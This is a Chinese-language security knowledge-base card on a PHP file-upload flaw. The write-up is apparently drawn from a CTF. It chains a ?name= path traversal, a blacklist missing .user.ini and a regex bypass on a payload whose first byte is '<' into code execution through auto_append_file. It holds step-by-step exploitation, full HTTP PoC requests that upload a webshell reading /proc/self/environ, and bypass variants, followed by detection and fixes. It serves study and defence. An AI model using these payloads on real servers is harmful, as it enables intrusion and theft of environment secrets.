---
id: web-generic-file-upload-user-ini-name-traversal-first-byte-regex-bypass
title: 扩展名黑名单漏 .user.ini + ?name= 路径穿越写 auto_append_file，内容正则 (/.+?</s) 被首字节 < 绕过
type: scenario
domain: web
path: web/generic/file-upload
technique: user-ini-auto-append-file-content-regex-first-byte-bypass
tags:
- php
- file-upload
- user-ini
- auto-append-file
- blacklist-bypass
- regex-bypass
- path-traversal
- include
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1020
  verified_at: '2026-12-10T02:33:50+08:00'
  notes: 已对照原文与upload.php.bak源码及图09-10核对：GET name覆盖文件名且可../、deny_ext漏ini、内容正则/.+?</s要求<前必有字符，首字节<的纯PHP可绕过，.user.ini auto_append_file=a.jpg两次请求触发，均一致；无sources/URL；未实测PoC
url: /docs/web/generic/file-upload/web-generic-file-upload-user-ini-name-traversal-first-byte-regex-bypass/
draft: false
kb_aliases:
- .user.ini 上传绕过
- auto_append_file 图片马
- name 参数覆盖文件名
- 内容过滤首字节绕过
- .+?< 正则绕过
---

## 一句话结论

上传接口的扩展名黑名单只列了 `php/asp/jsp/htaccess` 等常见脚本后缀、漏掉 `.ini`（`.user.ini`），且文件名可被 GET 参数 `name` 覆盖并能带 `../`；上传内容检查用正则 `/.+?</s`（要求 `<` 前至少有一个字符），因此只要 payload 文件的第一个字节就是 `<`（如纯 `<?php ... ?>`）即可绕过。把 `.user.ini` 写成 `auto_append_file=a.jpg`、再上传同目录的纯 PHP `a.jpg`，访问任意 PHP 页面时即执行该图片内容。

## 原理

- **文件名与路径可控**：源码 `if (isset($_GET['name'])) { $file_name = $_GET['name']; } else { $file_name = basename($_FILES['name']['name']); }`，攻击者用 `?name=../.user.ini` 即可指定落盘路径（`UPLOAD_PATH` 拼接后穿越到上传目录的上级/Web 根），`?name=../a.jpg` 同理。
- **黑名单缺项**：`$deny_ext` 只列出 `php/php5/php4/php3/php2/html/htm/phtml/pht/jsp/.../swf/htaccess`，没有 `ini`/`user.ini`，所以 `.user.ini` 通过扩展名校验。
- **内容正则的正常意图与缺陷**：`if (preg_match('/.+?</s', $file_content)) { 拒绝 }` 意图拦截“HTML 标签/脚本”内容；但 `.+?<` 要求 `<` 之前至少有一个字符参与匹配。若文件内容以 `<` 开头（如 `<?php system(...)?>`），从第 0 个字符起无法匹配 `. +?`，正则不命中，内容放行。带 `GIF89a` 前缀的图片马反而会被拦。
- **执行链**：`.user.ini` 的 `auto_append_file=a.jpg`（PHP-FPM/CGI 的 per-directory 配置）会让同目录 PHP 脚本执行后自动 append 包含 `a.jpg`；`a.jpg` 内容是纯 PHP 代码，被 PHP 解析执行。由于 `.user.ini` 只对“当前目录及子目录的 PHP 脚本”生效，需保证上传落点位于 Web 根/脚本所在目录（本题用 `../` 把文件写到 uploads 的上级）。

## 触发条件

- 上传接口允许通过参数（GET/POST）覆盖文件名或路径，且存在 `../` 穿越/黑名单漏掉 `.ini`。
- 上传目录的上级或当前目录存在可访问的 PHP 脚本（`.user.ini` 生效范围）。
- Web 服务器使用 PHP-FPM/CGI 且接受 `.user.ini`（`user_ini.filename` 默认 `.user.ini`）。
- 内容过滤正则存在“`<` 前必须有字符”一类缺陷，允许首字节 `<` 的纯 PHP 文件通过。

## 利用步骤

1. 扫描/泄露拿到 `upload.php.bak` 源码，确认扩展名黑名单、`?name=` 覆盖与内容正则。
2. 上传 `.user.ini`：`POST /upload.php?name=../.user.ini`，multipart 文件内容为 `auto_append_file=a.jpg`。
3. 上传 payload 文件：`POST /upload.php?name=../a.jpg`，multipart 文件内容为 `<?php system('cat /proc/self/environ')?>`（首字节即 `<`）。
4. 访问同目录任意 PHP 页面（或上传目录下的 PHP 入口），`.user.ini` 生效，`a.jpg` 被 append 执行，命令回显/外带。
5. 原文环境中“发两次请求”即拿到 flag（首次请求写入/生效，二次请求触发执行）。

## PoC

```http
POST /upload.php?name=../.user.ini HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="name"; filename="output.png"
Content-Type: image/png

auto_append_file=a.jpg
------X
Content-Disposition: form-data; name="submit"

上传文件
------X--
```

```http
POST /upload.php?name=../a.jpg HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="name"; filename="output.png"
Content-Type: image/png

<?php system('cat /proc/self/environ')?>
------X
Content-Disposition: form-data; name="submit"

上传文件
------X--
```

## 变体与关联

- 变体：`auto_append_file` 可换 `auto_prepend_file`；`.jpg` 可换 `.txt`、`.png` 等任意非黑名单后缀；内容过滤若拦 `<?php` 可用 `<?=` 短标签或分段拼接。
- 变体：`.user.ini` 不可用时可用 `.htaccess` 的 `php_value auto_prepend_file`/`SetHandler`（需 `AllowOverride` 允许）。
- 关联：[[web-generic-file-upload-ourphp-user-ini-blacklist-cnvd-2021-18284]]（同为 `.user.ini`/auto_prepend 图片马，但入口是 CMS 模板编辑器写文件、无本卡的 GET name 穿越与首字节正则绕过）；[[web-generic-file-upload-htaccess-auto-append-php-filter-base64]]（htaccess 等价配置入口）。
- 关联：文件内容“首字节 `<` 绕过 `.+?<`”的正则缺陷与常见“前 1KB 扫描/熵检测”绕过思路相反，可对照 [[web-generic-file-upload-ai-first-1kb-scan-padding-htaccess-webshell]]。

## 检测与防御

- 检测：上传目录或 Web 根出现 `.user.ini`、`.htaccess` 等配置文件；`upload.php?name=../` 形式的穿越请求；文件内容以 `<?php`/`<?=` 开头但扩展名为图片/文本。
- 检测：同一 IP 连续上传配置文件 + 图片文件，随后访问 PHP 页面。
- 修复：扩展名黑名单改为白名单（图片仅 jpg/png/gif）且保存时重命名；禁止文件名/路径参数含 `/`、`..`；内容检查改为“是否包含 `<?`/`<?=`”并做图片解码校验；上传目录禁止 `.user.ini` 生效（`user_ini.filename=` 置空）。
- 加固：上传文件存到 Web 根之外、用下载接口读取；上传目录关闭 PHP 解析；PHP-FPM 使用 `open_basedir` 与只读配置。
